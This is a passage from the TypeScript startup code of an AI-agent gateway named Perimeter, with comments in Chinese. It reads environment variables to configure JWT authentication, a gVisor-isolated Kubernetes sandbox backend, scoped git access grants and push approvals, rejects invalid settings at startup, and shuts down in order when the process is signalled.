		modelScopedKey = /^[0-9a-fA-F]+$/.test(raw) && raw.length % 2 === 0 ? Buffer.from(raw, "hex") : Buffer.from(raw, "base64url");
		if (modelScopedKey.length < 32) throw new Error("PERIMETER_MODEL_SCOPED_KEY 解码后不足 32 字节（接受 hex 或 base64url）");
	}
	// 两种模式都生效；不设置时保持网关内部默认（50 个会话、审批 120s）。非法值启动期拒绝，不静默回退。
	const positive = (name: string, max = Number.MAX_SAFE_INTEGER): number | undefined => {
		if (!process.env[name]) return undefined;
		const value = Number(process.env[name]);
		if (!Number.isSafeInteger(value) || value <= 0 || value > max) throw new Error(`${name} 必须为正整数${max < Number.MAX_SAFE_INTEGER ? `且不超过 ${max}` : ""}：${process.env[name]}`);
		return value;
	};
	const maxSessions = positive("PERIMETER_MAX_SESSIONS");
	// setTimeout 超过 2^31-1 毫秒会立刻触发，审批会瞬间过期
	const approvalTimeoutMs = positive("PERIMETER_APPROVAL_TIMEOUT_MS", 2_147_483_647);
	const base = {
		...(maxSessions !== undefined ? { maxSessions } : {}),
		...(approvalTimeoutMs !== undefined ? { approvalTimeoutMs } : {}),
		port: Number(process.env.PORT ?? 8787),
		host: process.env.HOST ?? "127.0.0.1",
		policyFile: process.env.PERIMETER_POLICY_FILE ?? join(root, "config/policy.yaml"),
		auditFile: process.env.PERIMETER_AUDIT_FILE ?? join(root, "audit-data/audit.jsonl"),
		workspaceRoot: process.env.PERIMETER_WORKSPACES ?? join(root, "workspaces"),
		webRoot: join(root, "web"),
		model: {
			baseUrl: process.env.PERIMETER_MODEL_GATEWAY_URL ?? "http://127.0.0.1:8080/v1",
			token: process.env.PERIMETER_MODEL_PROXY_TOKEN ?? "", model: process.env.PERIMETER_MODEL ?? "default",
		},
		...(modelScopedKey ? { modelScopedKey } : {}),
	};
	// W12：审计父目录跟随显式 PERIMETER_AUDIT_FILE（容器里落在挂载卷内），不再写死仓库 audit-data/
	mkdirSync(dirname(base.auditFile), { recursive: true });
	// S3a：SIGTERM/SIGINT → 有界有序关闭（readiness 翻红 → 拒新 → drain → 逐项收尾 → 释放锁）。
	// 硬上限兜底：即使某个收尾步骤卡死，进程也以非零码退出，不悬挂。
	const DRAIN_MS = 30_000;
	const shutdownOnSignal = async (gw: Gateway) => {
		const hard = setTimeout(() => process.exit(1), DRAIN_MS + 15_000);
		hard.unref();
		try {
			await gw.shutdown({ drainMs: DRAIN_MS });
			process.exit(0);
		} catch (err) {
			console.error("有序关闭失败:", err instanceof Error ? err.message : err);
			process.exit(1);
		}
	};
	const wireShutdownSignals = (gw: Gateway) => {
		process.once("SIGTERM", () => { void shutdownOnSignal(gw); });
		process.once("SIGINT", () => { void shutdownOnSignal(gw); });
	};
	if (mode === "demo") {
		const token = process.env.PERIMETER_TOKEN ?? "dev-token";
		const gw = new Gateway({ ...base, mode, token });
		const port = await gw.listen();
		wireShutdownSignals(gw);
		console.log(`网关已启动（demo，仅限本机） http://127.0.0.1:${port}/`);
	} else {
		const scopes = JSON.parse(need("PERIMETER_GROUP_SCOPES")) as Record<string, { repo: string; team: string }>;
		// W12（控制面容器化）最小补齐：此前生产启动没有任何隔离后端/沙箱接线，
		// production 在这里必然撞上构造期守卫「必须显式配置受支持的隔离执行后端」。
		// 只补启动装配（kubectl 后端 + git 接线），业务逻辑零改动；docker 后端的
		// env 接线不做 —— K8s 部署走 kubectl，其余形态走显式装配脚本（fail-closed）。
		let backend: ExecutionBackend | undefined;
		if (process.env.PERIMETER_EXEC_BACKEND === "kubectl") {
			// W13-r1：显式无 runtimeClass 开关的启动期醒目告警（stderr；readyz 不受影响 ——
			// 这是「明知的偏差」不是故障）。真正的强制点在 KubectlBackend.provisionPlan：
			// 最终 manifest 缺 runtimeClassName 且本变量非 1 时固定类别拒绝创建沙箱。
			if (process.env.PERIMETER_SANDBOX_ALLOW_NO_RUNTIME_CLASS === "1") {
				console.error("⚠️⚠️ PERIMETER_SANDBOX_ALLOW_NO_RUNTIME_CLASS=1：沙箱将没有内核级隔离（runtimeClassName 缺失被显式放行）。仅限本地演练或明知的部署，生产禁止。");
			}
			backend = new KubectlBackend({
				podTemplate: process.env.PERIMETER_POD_TEMPLATE ?? "perimeter-sandbox-{session}",
				namespace: need("PERIMETER_EXEC_NAMESPACE"),
				templatePath: process.env.PERIMETER_SANDBOX_TEMPLATE ?? join(root, "deploy", "sandbox.yaml"),
				image: need("PERIMETER_SANDBOX_IMAGE"),
				// W12-r1：未设置/空 → 保留模板默认（gvisor），不再转 null（原写法会把「漏配」
				// 静默降级成「显式去掉 gVisor」）；仅非空值显式覆盖。production 不提供去掉
				// runtimeClass 的途径。
				runtimeClass: process.env.PERIMETER_SANDBOX_RUNTIME_CLASS || undefined,
				// W16：每会话 workspace PVC 的存储配置。size 缺省 10Gi（与旧 emptyDir 同尺）；
				// storageClass 缺省集群默认 —— 生产部署必须确认默认 SC 满足加密/备份要求
				// （或显式配置，见 deployment.md §env）。
				workspacePvc: {
					...(process.env.PERIMETER_SANDBOX_WORKSPACE_SIZE ? { size: process.env.PERIMETER_SANDBOX_WORKSPACE_SIZE } : {}),
					...(process.env.PERIMETER_SANDBOX_WORKSPACE_STORAGE_CLASS ? { storageClass: process.env.PERIMETER_SANDBOX_WORKSPACE_STORAGE_CLASS } : {}),
				},
			});
		} else if (process.env.PERIMETER_EXEC_BACKEND === "docker") {
			throw new Error("docker 后端没有 env 接线（control-plane 部署走 kubectl）；本地联调请写显式装配脚本");
		} else if (process.env.PERIMETER_EXEC_BACKEND) {
			throw new Error(`PERIMETER_EXEC_BACKEND 只支持 kubectl：${process.env.PERIMETER_EXEC_BACKEND}`);
		}
		// 未设置 PERIMETER_EXEC_BACKEND → 保持既有守卫：production 无隔离后端拒绝启动
		// B2 scoped git grants 三件套必须一起给（gitproxy production 侧要轮询 registry 端点）
		const grantMasterKey = process.env.PERIMETER_GIT_GRANT_MASTER_KEY;
		const registryInternalToken = process.env.PERIMETER_GIT_REGISTRY_INTERNAL_TOKEN;
		const grantWriteRefs = process.env.PERIMETER_GIT_WRITE_REFS ? JSON.parse(process.env.PERIMETER_GIT_WRITE_REFS) as string[] : undefined;
		const grantRepos = process.env.PERIMETER_GIT_REPOS ? JSON.parse(process.env.PERIMETER_GIT_REPOS) as { name: string; allowPush?: boolean; writeRefs?: string[] }[] : undefined;
		if (!!grantMasterKey !== !!registryInternalToken || !!registryInternalToken !== !!grantWriteRefs?.length) {
			throw new Error("PERIMETER_GIT_GRANT_MASTER_KEY / PERIMETER_GIT_REGISTRY_INTERNAL_TOKEN / PERIMETER_GIT_WRITE_REFS 必须三件一起配置");
		}
		const gitProxyUrl = process.env.PERIMETER_GIT_PROXY_URL;
		const scmHosts = list("PERIMETER_SCM_HOSTS");
		if (!!gitProxyUrl !== !!scmHosts.length) throw new Error("PERIMETER_GIT_PROXY_URL 与 PERIMETER_SCM_HOSTS 必须一起配置");
		// W12-r1：repoUrl 是服务端可信配置（PERIMETER_REPO_URL）。配 gitGrants 时必须同时
		// 配置 repoUrl 且已在 PERIMETER_GIT_REPOS 登记，启动期校验组合，不满足 fail-closed ——
		// 否则每个会话创建都会在签发端 scmGrantRepo 撞 null（运行期才爆）。
		const repoUrl = process.env.PERIMETER_REPO_URL;
		if (grantMasterKey) {
			if (!repoUrl) throw new Error("配置 gitGrants 时必须同时配置 PERIMETER_REPO_URL（签发端按它推导 repo 并校验登记）");
			if (!scmGrantRepo(repoUrl, grantRepos)) throw new Error(`PERIMETER_REPO_URL 必须已在 PERIMETER_GIT_REPOS 登记（host/path 全等）：${repoUrl}`);
		}
		if (repoUrl && !gitProxyUrl) throw new Error("PERIMETER_REPO_URL 必须搭配 PERIMETER_GIT_PROXY_URL（repoUrl 会话经 git 代理 clone）");
		// W16：空闲回收阈值可在部署侧显式配置（网关内部默认仍是 30min）。用于演练/
			// 验证空闲关闭行为；非正整数在启动期固定拒绝，不做静默回退。
		let idleTimeoutMs: number | undefined;
		if (process.env.PERIMETER_IDLE_TIMEOUT_MS) {
			idleTimeoutMs = Number(process.env.PERIMETER_IDLE_TIMEOUT_MS);
			if (!Number.isSafeInteger(idleTimeoutMs) || idleTimeoutMs <= 0) {
				throw new Error(`PERIMETER_IDLE_TIMEOUT_MS 必须为正整数：${process.env.PERIMETER_IDLE_TIMEOUT_MS}`);
			}
		}
		const staticGitProxyToken = process.env.PERIMETER_GIT_PROXY_TOKEN;
		if (gitProxyUrl && !grantMasterKey && !staticGitProxyToken) {
			throw new Error("未配置 gitGrants 时，PERIMETER_GIT_PROXY_URL 必须搭配 PERIMETER_GIT_PROXY_TOKEN（沙箱侧凭据域独立）");
		}
		// W22：push 审批 registry 开关（可选，值 = 待审批 TTL ms）。缺省不启用（命中保护路径
		// 维持硬拒）；启用时必须搭配 gitGrants（通道认证与活会话登记依赖），构造期强制。
		const pushApprovalsTtl = process.env.PERIMETER_PUSH_APPROVALS_TTL_MS;
		let pushApprovals: { ttlMs?: number } | undefined;
		if (pushApprovalsTtl !== undefined) {
			const ttl = Number(pushApprovalsTtl);
			if (!Number.isSafeInteger(ttl) || ttl < 60_000 || ttl > 24 * 60 * 60_000) {
				throw new Error(`PERIMETER_PUSH_APPROVALS_TTL_MS 必须为 1min..24h 的正整数：${pushApprovalsTtl}`);
			}
			if (!grantMasterKey) throw new Error("PERIMETER_PUSH_APPROVALS_TTL_MS 必须搭配 gitGrants 三件套（审批通道依赖 internalToken 与活会话登记）");
			pushApprovals = { ttlMs: ttl };
		}
		const gw = new Gateway({
			...base, mode,
			...(idleTimeoutMs !== undefined ? { idleTimeoutMs } : {}),
			auth: new JwtAuthenticator({
				issuer: need("PERIMETER_OIDC_ISSUER"), audience: need("PERIMETER_OIDC_AUDIENCE"),
				jwks: new RemoteJwks({ url: need("PERIMETER_OIDC_JWKS_URL") }),
				algorithms: list("PERIMETER_OIDC_ALGS").length ? list("PERIMETER_OIDC_ALGS") : undefined,
				groupsClaim: process.env.PERIMETER_OIDC_GROUPS_CLAIM,
			}),
			allowedHosts: list("PERIMETER_ALLOWED_HOSTS"), allowedOrigins: list("PERIMETER_ALLOWED_ORIGINS"),
			// W12-r1：集群内 service Host（gitproxy 轮询 registry 用），仅 /internal/ 路径额外接受
			...(list("PERIMETER_INTERNAL_HOSTS").length ? { internalHosts: list("PERIMETER_INTERNAL_HOSTS") } : {}),
			resolveScope: (_actor, principal) => principal ? scopeFromGroups(scopes)(principal) : undefined,
			...(repoUrl ? { repoUrl } : {}),
			...(backend ? { backend } : {}),
			...(grantMasterKey && registryInternalToken && grantWriteRefs ? { gitGrants: {
				masterKey: grantMasterKey, internalToken: registryInternalToken, writeRefs: grantWriteRefs,
				...(grantRepos?.length ? { repos: grantRepos } : {}),
			} } : {}),
			...(pushApprovals !== undefined ? { pushApprovals } : {}),
			...(gitProxyUrl ? { wiring: {
				proxyToken: base.model.token, modelGatewayUrl: base.model.baseUrl, model: base.model.model,
				gitProxyUrl, scmHosts,
				...(staticGitProxyToken ? { gitProxyToken: staticGitProxyToken } : {}),
				// 沙箱 HOME 是空目录，git 提交身份必须显式给（见 SandboxWiring 注释）
				...(process.env.PERIMETER_GIT_AUTHOR_NAME ? { authorName: process.env.PERIMETER_GIT_AUTHOR_NAME } : {}),
				...(process.env.PERIMETER_GIT_AUTHOR_EMAIL ? { authorEmail: process.env.PERIMETER_GIT_AUTHOR_EMAIL } : {}),
			} } : {}),
		});
		const port = await gw.listen();
		wireShutdownSignals(gw);
		// 生产不打印任何凭据或带凭据的 URL
		console.log(`网关已启动（production） 端口 ${port}`);
	}
}
